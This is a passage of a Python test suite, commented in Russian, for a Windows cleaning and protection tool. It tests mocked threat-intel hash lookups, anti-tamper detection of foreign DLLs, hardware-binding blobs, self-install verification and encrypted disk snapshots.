                resp = {'query_status': 'ok',
                        'data': [{'sha256_hash': 'e' * 64, 'malware_family': 'win.agenttesla',
                                  'tags': ['exe']}]}
            else:
                resp = {'query_status': 'no_result'}
            data = json.dumps(resp).encode('utf-8')
            self.send_response(200)
            self.send_header('Content-Type', 'application/json')
            self.send_header('Content-Length', str(len(data)))
            self.end_headers()
            self.wfile.write(data)

        def log_message(self, *_args):
            pass

    srv = HTTPServer(('127.0.0.1', 0), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    try:
        url = 'http://127.0.0.1:%d/' % srv.server_address[1]
        verdicts = ap.probe_hashes_async(['e' * 64, 'f' * 64], endpoint=url, workers=2)
        assert verdicts['e' * 64]['known'] is True, verdicts
        assert verdicts['e' * 64]['family'] == 'win.agenttesla'
        assert verdicts['f' * 64]['known'] is False, verdicts
        iocs = ap.probe_iocs_async(['185.22.1.1'], endpoint=url, workers=1)
        assert iocs['185.22.1.1']['hits'] == [('185.22.1.1', 'agenttesla', 75)], iocs

        tmp = tempfile.mkdtemp(prefix='dc_m94_')
        try:
            with open(os.path.join(tmp, 'fresh.exe'), 'wb') as f:
                f.write(b'MZ-not-known')
            app = make_app(tmp)
            saved = (ap.MB_ENDPOINT, ap.TF_ENDPOINT, ap._probe_roots, ap.has_network,
                     ap.sha256_file)
            ap.MB_ENDPOINT = url
            ap.TF_ENDPOINT = url
            ap._probe_roots = lambda a: [tmp]
            ap.has_network = lambda: True
            ap.sha256_file = lambda path: 'e' * 64
            try:
                out = ap.scan_async_probe(app)
            finally:
                (ap.MB_ENDPOINT, ap.TF_ENDPOINT, ap._probe_roots, ap.has_network,
                 ap.sha256_file) = saved
            assert all(f.module == 'M94' and f.action == 'report' for f in out), out
            assert any(f.kind == 'file' and f.risk == 'high'
                       and 'MalwareBazaar' in f.detail for f in out), out
            # офлайн-ветка: сети нет — единственная отчётная находка
            ap.has_network = lambda: False
            try:
                offline = ap.scan_async_probe(app)
            finally:
                ap.has_network = saved[3]
            assert len(offline) == 1 and offline[0].name == 'офлайн', offline
        finally:
            shutil.rmtree(tmp, ignore_errors=True)
    finally:
        srv.shutdown()
        srv.server_close()


@test
def t_M93_M94_registered():
    """M93/M94 в реестре: уровни/права/риски/scan — герметичный вызов.

    M93 — уровень 2, user-mode, medium; M94 — уровень 2, high; scan
    каждого модуля —callable; вызов scan(M94) на тестовом app с
    отключённой сетью возвращает список (находка «офлайн»), scan(M93)
    возвращает список на герметичных подменённых корнях.
    """
    import modules.asyncprobe as ap
    import modules.crossos as crossos
    from modules import MODULES, get_mod
    m93 = get_mod('M93')
    m94 = get_mod('M94')
    assert m93 is not None and m93['level'] == 2 and m93['admin'] is False
    assert m93['risk'] == 'medium' and m93['opt_in'] is False
    assert m93['scan'] is crossos.scan_cross_os
    assert m94 is not None and m94['level'] == 2 and m94['admin'] is False
    assert m94['risk'] == 'high' and m94['opt_in'] is False
    assert m94['scan'] is ap.scan_async_probe
    assert [m['id'] for m in MODULES][-5:] == ['M96', 'M97', 'M98', 'M99', 'M100']
    tmp = tempfile.mkdtemp(prefix='dc_m93m94_')
    try:
        app = make_app(tmp)
        saved_net, saved_roots = ap.has_network, crossos._user_roots
        ap.has_network = lambda: False
        crossos._user_roots = lambda a: [tmp]
        try:
            out93 = crossos.scan_cross_os(app)
            out94 = ap.scan_async_probe(app)
        finally:
            ap.has_network, crossos._user_roots = saved_net, saved_roots
        assert isinstance(out93, list) and isinstance(out94, list)
        assert out94 and out94[0].name == 'офлайн', out94
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_pycache_skips_self():
    """M26 scan_pycache: собственные __pycache__ не предлагаются (v3.8.8).

    Раньше находка по __pycache__ самой программы доходила до движка и
    отклонялась как self-protected — в сводке оставалась «ошибок: 1».
    Теперь self-пути исключаются ещё на скане; чужие __pycache__
    находятся как раньше.
    """
    import modules.caches as caches
    from core import selfguard
    tmp = tempfile.mkdtemp(prefix='dc_pyc_')
    try:
        os.makedirs(os.path.join(tmp, 'proj', 'core', '__pycache__'))
        os.makedirs(os.path.join(tmp, 'other', '__pycache__'))
        with open(os.path.join(tmp, 'proj', 'core', '__pycache__', 'x.cpython-310.pyc'), 'wb') as f:
            f.write(b'310')
        with open(os.path.join(tmp, 'other', '__pycache__', 'y.cpython-312.pyc'), 'wb') as f:
            f.write(b'312')
        real_up = os.environ.get('USERPROFILE')
        real_dir = selfguard.program_dir
        os.environ['USERPROFILE'] = tmp
        selfguard.program_dir = lambda: os.path.join(tmp, 'proj')
        try:
            app = make_app(tmp)
            out = caches.scan_pycache(app)
        finally:
            if real_up is None:
                os.environ.pop('USERPROFILE', None)
            else:
                os.environ['USERPROFILE'] = real_up
            selfguard.program_dir = real_dir
        targets = {f.target for f in out}
        assert os.path.join(tmp, 'other', '__pycache__') in targets, targets
        assert all(not t.startswith(os.path.join(tmp, 'proj')) for t in targets), targets
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_hwbind_deepclean_wiring():
    """DeepClean.py: стартовые щиты 3.8.8 подключены и пауза описана.

    В main() после selfguard.guard_runtime() вызываются hwbind.guard()
    и antitamper.guard() (SystemExit пробрасывается — отказ честный);
    нарушение целостности файлов БЛОКИРУЕТ запуск (return 3, было
    закомментировано); есть _pause_after_work и флаг --no-pause;
    sys.dont_write_bytecode отключает запись __pycache__.
    """
    import DeepClean as DC
    src = open(os.path.join(HERE, 'DeepClean.py'), encoding='utf-8').read()
    assert 'from core import hwbind\n        hwbind.guard()' in src, 'hwbind-щит не подключён'
    assert 'from core import antitamper\n        antitamper.guard()' in src, 'анти-тампер не подключён'
    assert 'def _pause_after_work(' in src and "'--no-pause' in (sys.argv or [])" in src
    assert 'sys.dont_write_bytecode = True' in src
    assert src.count('#return 3') == 0, 'блокировка целостности всё ещё закомментирована'
    assert 'return 3' in src
    assert hasattr(DC, 'build_parser')
    args = DC.build_parser().parse_args(['--no-pause'])
    assert args.no_pause is True


# --- 3.8.8-r2: dist-аудит рантайм-.pyd ---------------------------------------

@test
def t_dist_audit_runtime_pyd():
    """Dist-аудит различает рантайм-.pyd и НАШ .pyd (v3.8.8-r2).

    _asyncio/_bz2/_cffi_backend/_ctypes/_decimal — расширения рантайма
    CPython/зависимостей: Nuitka обязан положить их рядом с exe, это НЕ наш
    код (двойника .py в исходниках проекта нет) — их наличие в продукте НЕ
    брак: раньше аудит браковал собственную сборку «в дистрибутиве .pyd без
    --with-cython». Наш модуль как .pyd (двойник core/brain.py есть в
    исходниках) — читаемая копия нашего кода в продукте: брак, как и раньше.
    """
    import importlib.util as _u
    spec = _u.spec_from_file_location('BUILD_r2_audit', os.path.join(HERE, 'BUILD.py'))
    bp = _u.module_from_spec(spec)
    spec.loader.exec_module(bp)
    bp.ROOT = HERE
    bp.DIST = os.path.join(HERE, 'dist_r2_audit')
    msgs = []
    _say = bp.say
    bp.say = lambda m: msgs.append(m)
    try:
        shutil.rmtree(bp.DIST, ignore_errors=True)
        dist_dir = os.path.join(bp.DIST, 'DeepClean')
        os.makedirs(dist_dir, exist_ok=True)
        exe = os.path.join(dist_dir, 'DeepClean.exe')
        with open(exe, 'wb') as fh:
            fh.write(b'MZ' + os.urandom(600000))

        class _A:
            payload_secret = ''
        for extra in ('python310.dll', '_asyncio.pyd', '_bz2.pyd',
                      '_cffi_backend.pyd', '_ctypes.pyd', '_decimal.pyd'):
            with open(os.path.join(dist_dir, extra), 'wb') as fh:
                fh.write(b'MZ' + os.urandom(64))
        assert bp.build_payload(_A(), dist_dir), 'контейнер данных не собрался'
        assert bp.finalize(dist_dir, exe), 'ZIP-пакет не собрался'
        # 1) Рантайм-.pyd (двойников .py в проекте нет) — НЕ брак.
        assert bp.verify_product(_A(), dist_dir, exe) is True, \
            'dist-аудит забраковал рантайм-расширения CPython (_asyncio.pyd и др.)'
        assert any('рантайм-расширения CPython' in m for m in msgs), msgs[:10]
        # 2) НАШ .pyd (двойник core/brain.py в исходниках) — брак.
        os.makedirs(os.path.join(dist_dir, 'core'), exist_ok=True)
        with open(os.path.join(dist_dir, 'core', 'brain.pyd'), 'wb') as fh:
            fh.write(b'MZ' + os.urandom(64))
        bp.finalize(dist_dir, exe)  # манифест пересобран: причина брака одна — наш .pyd
        try:
            bp.verify_product(_A(), dist_dir, exe)
            raise AssertionError('dist-аудит пропустил наш модуль как .pyd')
        except SystemExit:
            pass
        assert any('.pyd без --with-cython' in m for m in msgs), msgs[:10]
    finally:
        bp.say = _say
        shutil.rmtree(bp.DIST, ignore_errors=True)



# --- 3.8.9: тесты первого запуска (antitamper 2 / hwbind-режимы / firstrun / selfdeploy) ---

@test
def t_antitamper_own_dist_regression():
    """Анти-тампер v3.8.9: свой дистрибутив больше НЕ бракуется (регрессия).

    Сценарий ложного отказа 3.8.8: exe запущен из папки В ПОЛЬЗОВАТЕЛЬ-
    СКОМ каталоге (Downloads) — собственные DeepClean.exe, python310.dll,
    python3.dll, VCRUNTIME140.dll браковались как «инъекции из
    user-каталога». Теперь: модули СВОЕГО дистрибутива (в т.ч. в форме
    \\\\?\\-пути и в onefile-каталоге) легитимны; чужой evil.dll из того
    же user-каталога — по-прежнему кандидат инъекции.
    """
    from core import antitamper
    tmp = tempfile.mkdtemp(prefix='dc_at2_')
    try:
        user_root = os.path.join(tmp, 'Downloads')
        own = os.path.join(user_root, 'DeepClean')
        onefile = os.path.join(tmp, 'onefile_tmp123')
        os.makedirs(own)
        os.makedirs(onefile)
        report = [(n, os.path.join(own, n)) for n in
                  ('DeepClean.exe', 'python310.dll', 'python3.dll', 'VCRUNTIME140.dll')]
        # onefile-распаковка: образ работает из %TEMP%\onefile_*, exe — из Downloads
        report.append(('DeepClean.exe', os.path.join(onefile, 'DeepClean.exe')))
        report.append(('python310.dll', os.path.join(onefile, 'python310.dll')))
        # рантайм сообщает onefile-каталог собственным корнем (как Nuitka)
        real_own_roots = antitamper.own_roots
        antitamper.own_roots = lambda: [own, onefile] + real_own_roots()
        try:
            suspects = antitamper.suspect_modules(report, own,
                                                 bad_roots=[user_root, tmp])
        finally:
            antitamper.own_roots = real_own_roots
        assert suspects == [], suspects
        # чужая DLL в user-каталоге ВНЕ собственного дистрибутива — брак
        evil = os.path.join(user_root, 'evil.dll')
        bad = antitamper.suspect_modules([('evil.dll', evil)], own,
                                         bad_roots=[user_root, tmp])
        assert [p for p, _w in bad] == [evil], bad
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_antitamper_path_forms():
    """Анти-тампер v3.8.9: канонизация форм путей (verbatim/8.3/варианты).

    strip_verbatim снимает \\\\?\\, \\\\.\\ и разворачивает \\\\?\\UNC\\;
    canonical даёт форму для сравнения; path_variants содержит и «как
    есть», и каноничную форму — сравнение больше не зависит от того,
    какой формой Windows отдал путь.
    """
    from core import antitamper
    assert antitamper.strip_verbatim('\\\\?\\C:\\x\\y.exe') == 'C:\\x\\y.exe'
    assert antitamper.strip_verbatim('\\\\.\\C:\\x') == 'C:\\x'
    assert antitamper.strip_verbatim('\\\\?\\UNC\\srv\\share\\f') == '\\\\srv\\share\\f'
    assert antitamper.strip_verbatim('C:\\plain\\path') == 'C:\\plain\\path'
    c = antitamper.canonical('\\\\?\\C:\\DC\\DeepClean.exe')
    assert c == os.path.normcase(os.path.normpath('C:\\DC\\DeepClean.exe')), c
    variants = antitamper.path_variants('\\\\?\\C:\\DC\\DeepClean.exe')
    assert os.path.normcase(os.path.normpath('C:\\DC\\DeepClean.exe')) in variants, variants
    # verbatim-форма собственного пути НЕ ломает признание «своим»
    own = 'C:\\Users\\u\\Downloads\\DeepClean'
    report = [('python310.dll', '\\\\?\\C:\\Users\\u\\Downloads\\DeepClean\\python310.dll'),
              ('DeepClean.exe', 'C:\\Users\\u\\Downloads\\DeepClean\\DeepClean.exe')]
    bad_root = 'C:\\Users\\u\\Downloads'
    assert antitamper.suspect_modules(report, own, bad_roots=[bad_root]) == []
    # страховка по имени рантайма: модуль в КАТАЛОГЕ exe — свой (любая форма)
    assert antitamper._same_dir('\\\\?\\C:\\DC\\python310.dll', ['C:\\DC'])
    assert not antitamper._same_dir('\\\\?\\C:\\TEMP\\python310.dll', ['C:\\DC'])


@test
def t_antitamper_runtime_name_backstop():
    """Анти-тампер v3.8.9: рантайм-имя в каталоге exe — легитимно.

    python310.dll/vcruntime140.dll/python3.dll В КАТАЛОГЕ exe — свой
    рантайм CPython/MSVC (страховка при несовпадении форм пути);
    ТАКОЕ ЖЕ имя в %TEMP% — кандидат инъекции (подмена рантайма).
    """
    from core import antitamper
    own = 'C:\\Users\\u\\Downloads\\DeepClean'
    temp = 'C:\\Users\\u\\AppData\\Local\\Temp'
    own_mods = [(n, own + '\\' + n) for n in
                ('python310.dll', 'python3.dll', 'vcruntime140.dll', 'ucrtbase.dll')]
    assert antitamper.suspect_modules(own_mods, own, bad_roots=[own, temp]) == []
    hijack = [('python310.dll', temp + '\\python310.dll')]
    bad = antitamper.suspect_modules(hijack, own, bad_roots=[own, temp])
    assert [p for p, _w in bad] == [temp + '\\python310.dll'], bad


@test
def t_firstrun_blob_roundtrip():
    """firstrun: блоб привязки — сборка/разбор/вырезка/повреждения.

    blob_build → blob_parse (roundtrip данных); блоб в самом конце
    байтов exe; blob_strip возвращает исходные байты без блоба; битый
    CRC и обрезанный блоб не разбираются (честный None).
    """
    from core import firstrun
    data = {'mode': 'pc', 'hwid': 'a' * 64, 'ts': 1700000000, 'v': 1}
    blob = firstrun.blob_build(data)
    assert blob.startswith(firstrun.BLOB_MAGIC) and blob.endswith(firstrun.BLOB_MAGIC)
    base = b'MZ' + os.urandom(512)
    assert firstrun.blob_parse(base + blob) == data
    assert firstrun.blob_strip(base + blob) == base
    # повторное вшивание идемпотентно: старый блоб вырезается
    blob2 = firstrun.blob_build({'mode': 'media', 'hwid': 'ABCD1234', 'v': 1})
    assert firstrun.blob_parse(base + blob + blob2) == {'mode': 'media',
                                                         'hwid': 'ABCD1234', 'v': 1}
    assert firstrun.blob_strip(base) == base  # без блоба — как есть
    corrupt = bytearray(base + blob)
    corrupt[-10] ^= 0xFF
    assert firstrun.blob_parse(bytes(corrupt)) is None
    assert firstrun.blob_parse(base + blob[:-3]) is None
    assert firstrun.blob_parse(base) is None
    assert firstrun.blob_parse(None) is None


@test
def t_firstrun_binding_file():
    """firstrun: вшивание привязки в файл и чтение обратно (вне exe).

    write_binding в посторонний файл: блоб появляется, read_binding
    возвращает данные; повторная запись не накапливает блобы; чтение
    отсутствующей привязки — None.
    """
    from core import firstrun
    tmp = tempfile.mkdtemp(prefix='dc_fr_')
    try:
        exe = os.path.join(tmp, 'DeepClean.exe')
        with open(exe, 'wb') as fh:
            fh.write(b'MZ' + os.urandom(2048))
        size0 = os.path.getsize(exe)
        assert firstrun.read_binding(exe) is None
        data = {'mode': 'pc', 'hwid': 'b' * 64, 'ts': 1, 'v': 1}
        assert firstrun.write_binding(exe, data) is True
        size1 = os.path.getsize(exe)
        assert size1 > size0
        assert firstrun.read_binding(exe) == data
        # перезапись: старый блоб вырезается, размер стабилен (± нового блоба)
        data2 = {'mode': 'media', 'hwid': 'DEAD0001', 'ts': 2, 'v': 1}
        assert firstrun.write_binding(exe, data2) is True
        assert firstrun.read_binding(exe) == data2
        size2 = os.path.getsize(exe)
        assert size2 - size1 < size1 - size0 + 1024  # блоб не удвоился
        # временный файл установки не остаётся
        assert not os.path.exists(exe + firstrun.NEW_TMP_SUFFIX)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_firstrun_manifest_update():
    """firstrun: после самопрошивки манифест SHA256SUMS.json обновляется.

    Хэш exe в манифесте меняется на фактический; целостность остальных
    файлов не трогается; verify_root по обновлённому манифесту — чисто.
    """
    from core import firstrun
    from core import integrity
    tmp = tempfile.mkdtemp(prefix='dc_frm_')
    try:
        exe = os.path.join(tmp, 'DeepClean.exe')
        with open(exe, 'wb') as fh:
            fh.write(b'MZ' + os.urandom(1024))
        with open(os.path.join(tmp, 'data.dat'), 'wb') as fh:
            fh.write(b'data')
        n = integrity.build_manifest(tmp)
        assert n >= 2
        with open(exe, 'ab') as fh:               # «самопрошивка»
            fh.write(firstrun.blob_build({'mode': 'pc', 'hwid': 'c' * 64, 'v': 1}))
        checked, problems = integrity.verify_root(tmp)
        assert problems, 'изменённый exe не замечен манифестом'
        assert firstrun.update_manifest(exe) is True
        checked, problems = integrity.verify_root(tmp)
        assert not problems, problems
        assert checked >= 2
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_firstrun_verify_modes():
    """firstrun: сверка привязки — машина (pc) и носитель (media).

    Подменяемые источники (герметичность): свой отпечаток/серийный
    номер — ок; чужие — отказ с причиной; пустая/чужая привязка —
    отказ; диагностические прогоны распознаются по флагам.
    """
    from core import firstrun
    ok, _why = firstrun.verify_binding({'mode': 'pc', 'hwid': 'f' * 64},
                                       fingerprint_fn=lambda: 'f' * 64)
    assert ok
    ok, why = firstrun.verify_binding({'mode': 'pc', 'hwid': 'f' * 64},
                                      fingerprint_fn=lambda: '0' * 64)
    assert not ok and 'машина' in why
    media = {'mode': 'media', 'hwid': 'ABCD1234',
             'exe': 'E:\\DeepClean\\DeepClean.exe'}
    ok, _why = firstrun.verify_binding(media, volume_serial_fn=lambda _r: 'ABCD1234')
    assert ok
    ok, why = firstrun.verify_binding(media, volume_serial_fn=lambda _r: 'FFFF0000')
    assert not ok and 'носитель' in why
    ok, _why = firstrun.verify_binding({'mode': 'pc', 'hwid': ''},
                                       fingerprint_fn=lambda: 'f' * 64)
    assert not ok
    ok, _why = firstrun.verify_binding('не словарь',
                                       fingerprint_fn=lambda: 'f' * 64)
    assert not ok
    assert firstrun.drive_root('E:\\DeepClean\\DeepClean.exe') == 'E:\\'
    assert firstrun.drive_root('/opt/dc/dc.exe').endswith((os.sep, ':\\'))
    assert firstrun.diagnostic_run(['--version']) is True
    assert firstrun.diagnostic_run(['--install-usb']) is True
    assert firstrun.diagnostic_run(['--install-to=D:\\X']) is True
    assert firstrun.diagnostic_run(['--silent', 'clean']) is False


@test
def t_hwbind_binding_modes():
    """hwbind v3.8.9: режимы привязки adaptive/build/off и диспетчер guard.

    В исходниках режима нет (''); staged-режимы читаются из consts;
    guard() в режимах adaptive/off молча разрешает (привязкой первого
    запуска управляет firstrun); легаси-сборка с одной обёрткой без
    режима трактуется как build (поведение 3.8.8 не меняется).
    """
    from core import hwbind
    from core import consts
    assert hwbind.binding_mode() == ''  # исходники: констант нет
    assert hwbind.guard() is None
    saved_mode = getattr(consts, 'HWBIND_MODE', None)
    saved_salt = getattr(consts, 'HWBIND_SALT', None)
    saved_mask = getattr(consts, 'HWBIND_MASK', None)
    try:
        for mode, expect in (('adaptive', 'adaptive'), ('build', 'build'),
                             ('off', 'off'), ('weird', 'adaptive')):
            consts.HWBIND_MODE = mode
            assert hwbind.binding_mode() == expect, mode
        # легаси: есть обёртка, нет режима → build (как 3.8.8)
        if hasattr(consts, 'HWBIND_MODE'):
            del consts.HWBIND_MODE
        consts.HWBIND_SALT = '00' * 16
        consts.HWBIND_MASK = 'ab' * 32
        assert hwbind.binding_mode() == 'build'
    finally:
        if saved_mode is None:
            if hasattr(consts, 'HWBIND_MODE'):
                del consts.HWBIND_MODE
        else:
            consts.HWBIND_MODE = saved_mode
        if saved_salt is None:
            if hasattr(consts, 'HWBIND_SALT'):
                del consts.HWBIND_SALT
        else:
            consts.HWBIND_SALT = saved_salt
        if saved_mask is None:
            if hasattr(consts, 'HWBIND_MASK'):
                del consts.HWBIND_MASK
        else:
            consts.HWBIND_MASK = saved_mask


@test
def t_selfdeploy_bar():
    """selfdeploy: полосы прогресса — границы и монотонность.

    bar(0,N) пустая, bar(N,N) полная на 100%, нулевой итог — 100%,
    заполнение растёт монотонно (визуализация установки/сверки).
    """
    from core import selfdeploy
    assert selfdeploy.bar(0, 10).startswith('░')
    assert selfdeploy.bar(10, 10).endswith('100%')
    assert '50' in selfdeploy.bar(5, 10)
    assert selfdeploy.bar(0, 0).endswith('100%')
    fills = [selfdeploy.bar(i, 10).count('█') for i in range(11)]
    assert fills == sorted(fills) and fills[0] == 0 and fills[-1] == 24


@test
def t_selfdeploy_dist_and_verify():
    """selfdeploy: состав установки и многопоточная сверка SHA-256.

    dist_files берёт весь продукт, КРОМЕ следов самопрошивки (*.old/
    *.dcnew) и журналов; refresh_manifest пересчитывает манифест;
    verify_files_mt (ThreadPoolExecutor) сверяет всё без расхождений и
    ловит подмену файла.
    """
    from core import selfdeploy
    tmp = tempfile.mkdtemp(prefix='dc_sd_')
    try:
        src = os.path.join(tmp, 'src')
        os.makedirs(os.path.join(src, 'sub'))
        files = {'DeepClean.exe': b'MZ' + os.urandom(300),
                 'deepclean_data.dat': b'dat',
                 'SHA256SUMS.json': b'{}',
                 'sub/x.pyd': b'pyd',
                 'DeepClean.exe.old': b'old',
                 'DeepClean.exe.dcnew': b'new',
                 'build.log': b'log'}
        for rel, blob in files.items():
            with open(os.path.join(src, *rel.split('/')), 'wb') as fh:
                fh.write(blob)
        got = [rel for rel, _f, _s in selfdeploy.dist_files(src)]
        assert 'DeepClean.exe' in got and 'deepclean_data.dat' in got
        assert 'sub/x.pyd' in got and 'SHA256SUMS.json' in got
        assert 'DeepClean.exe.old' not in got
        assert 'DeepClean.exe.dcnew' not in got
        assert 'build.log' not in got, got
        n = selfdeploy.refresh_manifest(src)
        assert n >= 4, n
        checked, problems = selfdeploy.verify_files_mt(src)
        assert not problems, problems
        assert checked >= 4
        # подмена файла ловится сверкой
        with open(os.path.join(src, 'deepclean_data.dat'), 'wb') as fh:
            fh.write(b'other')
        checked, problems = selfdeploy.verify_files_mt(src)
        assert problems and any('deepclean_data.dat' in p for p in problems)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_firstrun_deepclean_wiring():
    """DeepClean.py: подключение первого запуска и само-установщика.

    main() маршрутизирует --install-usb/--install-to/--selfcheck/
    --show-binding в core/selfdeploy.cli ДО привязок; после hwbind.guard()
    вызывается firstrun.ensure_first_run() (SystemExit пробрасывается);
    сборщик едет внутри продукта — builder.py на клиенте не нужен.
    """
    import DeepClean as DC
    src = open(os.path.join(HERE, 'DeepClean.py'), encoding='utf-8').read()
    assert 'from core import firstrun\n        firstrun.ensure_first_run()' in src, \
        'крюк первого запуска не подключён'
    assert 'from core import selfdeploy\n        return selfdeploy.cli(args)' in src, \
        'само-установщик не маршрутизируется'
    assert 'install_usb' in src and 'selfcheck' in src and 'show-binding' in src
    assert hasattr(DC, 'build_parser')
    args = DC.build_parser().parse_args(['--install-usb'])
    assert args.install_usb == '?', args.install_usb
    args = DC.build_parser().parse_args(['--install-usb', 'E:'])
    assert args.install_usb == 'E:'
    args = DC.build_parser().parse_args(['--install-to', 'D:\\Tools'])
    assert args.install_to == 'D:\\Tools'
    args = DC.build_parser().parse_args(['--selfcheck', '--show-binding'])
    assert args.selfcheck is True and args.show_binding is True



# --- 3.8.10: тесты сверки диска и снимка данных (анти-тампер-3, M95 diskverify) ---

@test
def t_antitamper_badroots_normcase():
    """Анти-тампер v3.8.10: bad-корни сравниваются в каноничной форме.

    Регрессия ложного отрицания v3.8.9 (видно ТОЛЬКО на настоящей
    Windows, на Linux-стенде незаметно): os.path.normcase на Windows
    опускает регистр путей, а bad-корни от вызывающего кода («сырые»
    строки со смешанным регистром) сравнивались БЕЗ нормализации —
    чужой evil.dll из user-каталога и подменённый рантайм в %TEMP%
    НЕ флаговались (AssertionError: []). Здесь normcase Windows
    симулируется подменой на любой платформе — ловится везде.
    """
    from core import antitamper
    own = 'C:\\Users\\U\\Downloads\\DeepClean'
    user_root = 'C:\\Users\\U\\Downloads'
    temp = 'C:\\Users\\U\\AppData\\Local\\Temp'
    real_normcase = os.path.normcase
    try:
        os.path.normcase = lambda p: str(p).lower()  # как на Windows
        report = [('python310.dll', own + '\\python310.dll'),
                  ('DeepClean.exe', own + '\\DeepClean.exe'),
                  ('evil.dll', user_root + '\\evil.dll'),
                  ('python310.dll', temp + '\\python310.dll')]
        bad = antitamper.suspect_modules(report, own, bad_roots=[user_root, temp])
        assert [p for p, _w in bad] == [user_root + '\\evil.dll',
                                        temp + '\\python310.dll'], bad
        # каноничная форма корня — идемпотентна (повторная нормализация не ломает)
        assert antitamper._norm_root(own) == antitamper._norm_root(
            antitamper._norm_root(own))
    finally:
        os.path.normcase = real_normcase


@test
def t_diskverify_manifest_roundtrip():
    """M95: снимок диска — съёмка, deep-хэши, шифрование, повреждения.

    manifest_build снимает все файлы дерева ([размер, mtime_ns, '']),
    deep-режим считает SHA-256 (сверяется с hashlib); снимок
    сохраняется ТОЛЬКО зашифрованным (AES-256-GCM) и читается обратно;
    подменённый байт → ValueError; просроченный дедлайн → честный
    truncated без зависания.
    """
    from modules import diskverify
    import hashlib
    tmp = tempfile.mkdtemp(prefix='dc_dv1_')
    try:
        root = os.path.join(tmp, 'disk')
        os.makedirs(os.path.join(root, 'sub'))
        with open(os.path.join(root, 'a.txt'), 'wb') as fh:
            fh.write(b'A' * 100)
        with open(os.path.join(root, 'sub', 'b.bin'), 'wb') as fh:
            fh.write(b'B' * 2048)
        m = diskverify.manifest_build([root], mode='fast')
        assert m['format'] == 'dc-diskmanifest/1' and m['count'] == 2, m['count']
        assert m['truncated'] is False
        fa = m['files'][os.path.join(root, 'a.txt')]
        assert fa[0] == 100 and fa[2] == '', fa
        d = diskverify.manifest_build([root], mode='deep')
        fb = d['files'][os.path.join(root, 'sub', 'b.bin')]
        assert fb[0] == 2048
        assert fb[2] == hashlib.sha256(b'B' * 2048).hexdigest(), fb
        # несуществующий корень молча пропускается
        m2 = diskverify.manifest_build([os.path.join(tmp, 'no-such'), root])
        assert m2['count'] == 2, m2['count']
        # шифрованный round-trip + подмена ловится тегом GCM
        path = os.path.join(tmp, 'snap.dat')
        diskverify.manifest_save(path, 'sec-тест', m)
        assert diskverify.manifest_load(path, 'sec-тест')['count'] == 2
        raw = open(path, 'rb').read()
        raw = raw[:-1] + bytes([raw[-1] ^ 0xFF])
        open(path, 'wb').write(raw)
        try:
            diskverify.manifest_load(path, 'sec-тест')
            assert False, 'подмена снимка НЕ обнаружена'
        except ValueError:
            pass
        try:
            diskverify.manifest_load(path, 'чужой-секрет')
            assert False, 'чужой секрет НЕ отклонён'
        except ValueError:
            pass
        # просроченный дедлайн: мгновенный пустой снимок, truncated=True
        past = time.monotonic() - 1.0
        late = diskverify.manifest_build([root], deadline=past)
        assert late['count'] == 0 and late['truncated'] is True, late
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_diskverify_diff():
    """M95: сверка двух снимков — новые/изменённые/пропавшие (чистая).

    manifest_diff на синтетических словарях детерминирован и точен;
    на живом дереве ловит созданный, изменённый (размер) и удалённый
    файлы; diff_total сходится с длиной категорий.
    """
    from modules import diskverify
    old = {'files': {'/a': [1, 10, ''], '/b': [2, 20, ''], '/c': [3, 30, '']}}
    new = {'files': {'/a': [1, 10, ''], '/b': [9, 20, ''], '/d': [4, 40, '']}}
    d = diskverify.manifest_diff(old, new)
    assert d == {'new': ['/d'], 'changed': ['/b'], 'missing': ['/c'],
                 'unchanged': 1}, d
    # изменённый SHA-256 (deep) ловится даже при совпавших размере/mtime
    old2 = {'files': {'/x': [5, 7, 'aa']}}
    new2 = {'files': {'/x': [5, 7, 'bb']}}
    assert diskverify.manifest_diff(old2, new2)['changed'] == ['/x']
    assert diskverify.manifest_diff(None, None) == {
        'new': [], 'changed': [], 'missing': [], 'unchanged': 0}
    assert diskverify.diff_total(d) == 3 and diskverify.diff_total(None) == 0
    # живое дерево: создать/изменить/удалить → ровно эти категории
    tmp = tempfile.mkdtemp(prefix='dc_dv2_')
    try:
        root = os.path.join(tmp, 't')
        os.makedirs(root)
        keep = os.path.join(root, 'keep.txt')
        gone = os.path.join(root, 'gone.txt')
        for p in (keep, gone):
            with open(p, 'wb') as fh:
                fh.write(b'data')
        first = diskverify.manifest_build([root])
        with open(os.path.join(root, 'born.txt'), 'wb') as fh:
            fh.write(b'new')
        with open(keep, 'ab') as fh:
            fh.write(b'-more-bytes')  # размер меняется надёжно
        os.remove(gone)
        second = diskverify.manifest_build([root])
        d2 = diskverify.manifest_diff(first, second)
        assert d2['new'] == [os.path.join(root, 'born.txt')], d2
        assert d2['changed'] == [keep], d2
        assert d2['missing'] == [gone], d2
        assert d2['unchanged'] == 0, d2
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_diskverify_registered_scan():
    """M95: регистрация и отчётный скан сверки всего диска.

    Реестр вырос до 95 модулей M01-M95 (нумерация непрерывна, scan
    callable, clean отсутствует); скан без снимка честно сообщает
    «инициализируйте --disk-verify»; со снимком — находки-отчёты по
    категориям изменений (action='report', ничего не удаляется).
    Контракт: verify_roots/default_path подменяются временным каталогом.
    """
    from modules import MODULES, get_mod
    from modules import diskverify
    assert len(MODULES) == 100
    assert get_mod('M95') is not None
    assert get_mod('M95')['scan'] is diskverify.scan_disk_verify
    assert get_mod('M95')['clean'] is None
    tmp = tempfile.mkdtemp(prefix='dc_dv3_')
    real_roots, real_path = diskverify.verify_roots, diskverify.default_path
    try:
        root = os.path.join(tmp, 'd')
        os.makedirs(root)
        with open(os.path.join(root, 'f1.txt'), 'wb') as fh:
            fh.write(b'one')
        snap = os.path.join(tmp, 'deepclean_disk.dat')
        diskverify.verify_roots = lambda app=None: [root]
        diskverify.default_path = lambda: snap
        # без снимка — единственная информационная находка «инициализируйте»
        out = diskverify.scan_disk_verify(None)
        assert len(out) == 1 and out[0].action == 'report', out
        assert '--disk-verify' in out[0].detail, out[0].detail
        # снимок → изменения → отчётные находки по категориям
        first = diskverify.manifest_build([root])
